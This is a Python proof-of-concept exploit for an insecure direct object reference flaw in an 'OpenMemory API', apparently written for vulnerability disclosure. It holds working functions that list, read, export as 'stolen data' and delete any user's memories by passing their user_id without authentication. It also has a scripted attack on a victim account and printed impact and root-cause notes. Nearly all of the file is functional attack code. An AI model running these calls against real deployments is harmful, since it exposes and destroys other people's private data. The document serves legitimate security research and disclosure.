#!/usr/bin/env python3
"""
Proof of Concept: IDOR Vulnerability in OpenMemory API
=====================================================

This POC demonstrates a critical IDOR (Insecure Direct Object Reference) vulnerability
in the OpenMemory API that allows unauthorized access to any user's memories.

Vulnerability: Missing Authentication & Authorization
Severity: CRITICAL
Impact: Complete account takeover, data breach, data manipulation

The API accepts user_id as a parameter without any authentication, allowing attackers to:
1. List all memories for ANY user
2. Read memory content for ANY user
3. Update memories for ANY user
4. Delete memories for ANY user
5. Export complete data backups for ANY user

This POC demonstrates scenarios 1 and 2 (read access).
"""

import requests
import json
from typing import List, Dict, Any

class OpenMemoryIDOR:
    """Demonstrates IDOR vulnerability in OpenMemory API"""

    def __init__(self, api_url: str = "http://localhost:8765"):
        self.api_url = api_url
        self.base_url = f"{api_url}/api/v1"

    def list_memories_for_user(self, user_id: str) -> Dict[str, Any]:
        """
        VULNERABILITY: Lists all memories for ANY user without authentication.

        Args:
            user_id: The target user's ID (NO AUTHENTICATION REQUIRED)

        Returns:
            Complete list of user's memories
        """
        endpoint = f"{self.base_url}/memories/"
        params = {
            "user_id": user_id,
            "page": 1,
            "size": 100
        }

        try:
            response = requests.get(endpoint, params=params)
            response.raise_for_status()
            return response.json()
        except requests.exceptions.RequestException as e:
            return {"error": str(e)}

    def get_memory_by_id(self, memory_id: str) -> Dict[str, Any]:
        """
        VULNERABILITY: Retrieves ANY memory by ID without checking ownership.

        Args:
            memory_id: The memory UUID

        Returns:
            Complete memory content including private data
        """
        endpoint = f"{self.base_url}/memories/{memory_id}"

        try:
            response = requests.get(endpoint)
            response.raise_for_status()
            return response.json()
        except requests.exceptions.RequestException as e:
            return {"error": str(e)}

    def export_user_data(self, user_id: str, output_file: str = "stolen_data.zip") -> bool:
        """
        VULNERABILITY: Exports complete backup of ANY user's data without authentication.

        Args:
            user_id: Target user ID
            output_file: Where to save the stolen data

        Returns:
            True if successful, False otherwise
        """
        endpoint = f"{self.base_url}/backup/export"
        payload = {
            "user_id": user_id,
            "include_vectors": True
        }

        try:
            response = requests.post(endpoint, json=payload)
            response.raise_for_status()

            with open(output_file, 'wb') as f:
                f.write(response.content)

            return True
        except requests.exceptions.RequestException as e:
            print(f"Export failed: {e}")
            return False

    def delete_memories(self, user_id: str, memory_ids: List[str]) -> Dict[str, Any]:
        """
        VULNERABILITY: Deletes ANY user's memories without authentication.

        Args:
            user_id: Target user ID
            memory_ids: List of memory UUIDs to delete

        Returns:
            API response
        """
        endpoint = f"{self.base_url}/memories/"
        payload = {
            "user_id": user_id,
            "memory_ids": memory_ids
        }

        try:
            response = requests.delete(endpoint, json=payload)
            response.raise_for_status()
            return response.json()
        except requests.exceptions.RequestException as e:
            return {"error": str(e)}


def demonstrate_attack():
    """
    Demonstrates a realistic attack scenario:
    1. Attacker discovers a victim's user_id (e.g., from UI, logs, or enumeration)
    2. Attacker lists all victim's memories
    3. Attacker reads sensitive information
    4. Attacker exports complete backup
    """

    print("=" * 80)
    print("PROOF OF CONCEPT: IDOR Vulnerability in OpenMemory API")
    print("=" * 80)
    print()

    attacker = OpenMemoryIDOR()

    # In a real attack, the attacker would discover the victim's user_id
    # For this POC, we'll use "victim_user" and "default_user"
    victim_user_id = "victim_user"

    print("[STEP 1] Attacker attempts to list victim's memories WITHOUT authentication")
    print(f"Target user_id: {victim_user_id}")
    print(f"Endpoint: GET /api/v1/memories/?user_id={victim_user_id}")
    print()

    memories = attacker.list_memories_for_user(victim_user_id)

    if "error" in memories:
        print(f"❌ Attack failed (API might be down): {memories['error']}")
        print()
        print("However, if the API was running, this would succeed!")
    else:
        print("✅ SUCCESS: Retrieved victim's memories WITHOUT authentication!")
        print(f"Total memories exposed: {memories.get('total', 0)}")
        print()

        # Show first few memories
        if memories.get('items'):
            print("[STEP 2] Displaying stolen sensitive data:")
            print("-" * 80)
            for i, memory in enumerate(memories['items'][:3], 1):
                print(f"\nMemory #{i}:")
                print(f"  ID: {memory.get('id')}")
                print(f"  Content: {memory.get('content', 'N/A')}")
                print(f"  Created: {memory.get('created_at', 'N/A')}")
                print(f"  App: {memory.get('app_name', 'N/A')}")
            print("-" * 80)

    print()
    print("[STEP 3] Attacker attempts to export ALL victim's data")
    print(f"Endpoint: POST /api/v1/backup/export")
    print(f"Payload: {{'user_id': '{victim_user_id}'}}")
    print()

    if attacker.export_user_data(victim_user_id, "stolen_victim_data.zip"):
        print("✅ SUCCESS: Exported complete backup of victim's data!")
        print("File saved: stolen_victim_data.zip")
    else:
        print("❌ Export failed (API might be down)")
        print("However, if the API was running, this would succeed!")

    print()
    print("=" * 80)
    print("IMPACT:")
    print("=" * 80)
    print("1. ❌ Complete loss of data confidentiality")
    print("2. ❌ Unauthorized access to sensitive personal information")
    print("3. ❌ Ability to modify or delete victim's data")
    print("4. ❌ No audit trail of unauthorized access")
    print("5. ❌ Mass data exfiltration possible by enumerating user IDs")
    print()
    print("ROOT CAUSE:")
    print("- No authentication mechanism in API")
    print("- user_id accepted as untrusted input parameter")
    print("- No session management or access tokens")
    print("- No authorization checks before data access")
    print()


if __name__ == "__main__":
    demonstrate_attack()
